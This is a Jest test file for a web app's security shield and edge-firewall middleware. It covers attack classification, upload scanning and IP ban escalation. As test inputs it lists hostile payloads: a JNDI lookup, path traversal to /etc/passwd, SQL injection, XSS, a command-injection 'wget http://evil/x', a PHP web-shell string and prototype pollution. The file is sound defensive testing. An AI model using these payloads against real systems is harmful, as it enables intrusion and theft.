// services/securityShield.js — attack detection, ban escalation, trusted IPs, upload scan.
const express = require('express');
const request = require('supertest');

const shield = require('../../services/securityShield');
const { createEdgeFirewall } = require('../../middleware/edgeFirewall');

const fakeReq = (ip, url = '/x') => ({ ip, originalUrl: url, get: () => '', headers: {}, socket: {} });
const PNG = Buffer.from('89504e470d0a1a0a0000000d49484452', 'hex');

beforeEach(() => {
  process.env.FIREWALL_BAN_ENABLED = 'true';
  delete process.env.FIREWALL_TRUSTED_IPS;
  shield._reset();
});
afterAll(async () => {
  delete process.env.FIREWALL_BAN_ENABLED;
  try { await require('../../db').pool.query("DELETE FROM firewall_bans WHERE ip LIKE '203.0.113.%'"); } catch (_) { /* no db */ }
});

describe('classify', () => {
  test.each([
    ['/games?q=${jndi:ldap://x/a}', 'critical'],
    ['/x?file=../../etc/passwd', 'critical'],
    ['/x?id=1%20UNION%20SELECT%20password%20FROM%20users', 'critical'],
    ['/x?q=%3Cscript%3Ealert(1)%3C/script%3E', 'high'],
    ["/x?id=1' or '1'='1", 'high'],
    ['/x?h=a;wget http://evil/x', 'high']
  ])('%s → %s', (url, sev) => {
    expect(shield.classifyUrl({ originalUrl: url }).severity).toBe(sev);
  });
  test('ordinary URLs and text pass', () => {
    for (const u of ['/games?q=gates of olympus', '/games?category=slots&page=2', '/profile', '/api/matches?date=2026-12-15', '/search?q=select a game']) {
      expect(shield.classifyUrl({ originalUrl: u })).toBeNull();
    }
    expect(shield.classifyBody({ message: 'হ্যালো, আমার উইথড্র কবে আসবে? select any union bank' })).toBeNull();
  });
  test('body: critical patterns and prototype pollution keys', () => {
    expect(shield.classifyBody({ name: '<?php system($_GET[c]); ?>' }).severity).toBe('critical');
    expect(shield.classifyBody(JSON.parse('{"__proto__":{"isAdmin":true}}')).reason).toBe('prototype_pollution');
  });
});

describe('uploads', () => {
  test('clean image passes; image with hidden code or executable is caught', () => {
    expect(shield.scanUpload(Buffer.concat([PNG, Buffer.alloc(200, 1)]))).toBeNull();
    expect(shield.scanUpload(Buffer.concat([PNG, Buffer.from('<?php echo 1; ?>')]))).toMatch(/hidden_code/);
    expect(shield.scanUpload(Buffer.concat([PNG, Buffer.from('<SCRIPT>x</script>')]))).toMatch(/hidden_code/);
    expect(shield.scanUpload(Buffer.from('MZ\x90\x00'))).toMatch(/executable/);
  });
  test('malicious upload bans the IP at once', async () => {
    const req = fakeReq('203.0.113.10');
    expect(await shield.rejectMaliciousUpload(req, Buffer.concat([PNG, Buffer.from('<?php x')]))).toBe(true);
    expect(shield.isBlocked('203.0.113.10')).toBe(true);
  });
});

describe('strikes and bans', () => {
  test('medium ×4 → banned; ban lengths grow on repeat', async () => {
    const req = fakeReq('203.0.113.11');
    for (let i = 0; i < 3; i++) expect((await shield.report(req, { reason: 't', severity: 'medium' })).banned).toBe(false);
    const first = await shield.report(req, { reason: 't', severity: 'medium' });
    expect(first).toEqual({ banned: true, banSec: 1800 });
    const second = await shield.ban(req, { reason: 't', severity: 'high' });
    expect(second.banSec).toBe(6 * 3600);
  });
  test('critical starts at 24 hours', async () => {
    expect((await shield.report(fakeReq('203.0.113.12'), { reason: 't', severity: 'critical' })).banSec).toBe(86400);
  });
  test('trusted IPs (FIREWALL_TRUSTED_IPS, CIDR) are never banned', async () => {
    process.env.FIREWALL_TRUSTED_IPS = '203.0.113.0/28';
    expect((await shield.report(fakeReq('203.0.113.13'), { reason: 't', severity: 'critical' })).banned).toBe(false);
    expect(shield.isBlocked('203.0.113.13')).toBe(false);
  });
});

describe('edge firewall uses the shield', () => {
  const app = () => {
    const a = express();
    a.set('trust proxy', false);
    a.use(createEdgeFirewall({ banEnabled: true, onBan: async () => {} }));
    a.use((req, res, next) => (req.method === 'GET' ? res.send('ok') : next()));
    a.post('/wallet-callback/x', (req, res) => res.send('cb'));
    return a;
  };
  test('attack in the query → 403 and the IP stays blocked; normal pages still work for others', async () => {
    const a = app();
    expect((await request(a).get('/games?q=gates')).status).toBe(200);
    expect((await request(a).get('/x?u=${jndi:ldap://e/a}')).status).toBe(403);
    expect((await request(a).get('/games')).status).toBe(403);
  });
  test('callback paths are never blocked', async () => {
    const a = app();
    await request(a).get('/x?u=${jndi:ldap://e/a}');
    expect((await request(a).post('/wallet-callback/x')).status).toBe(200);
  });
});
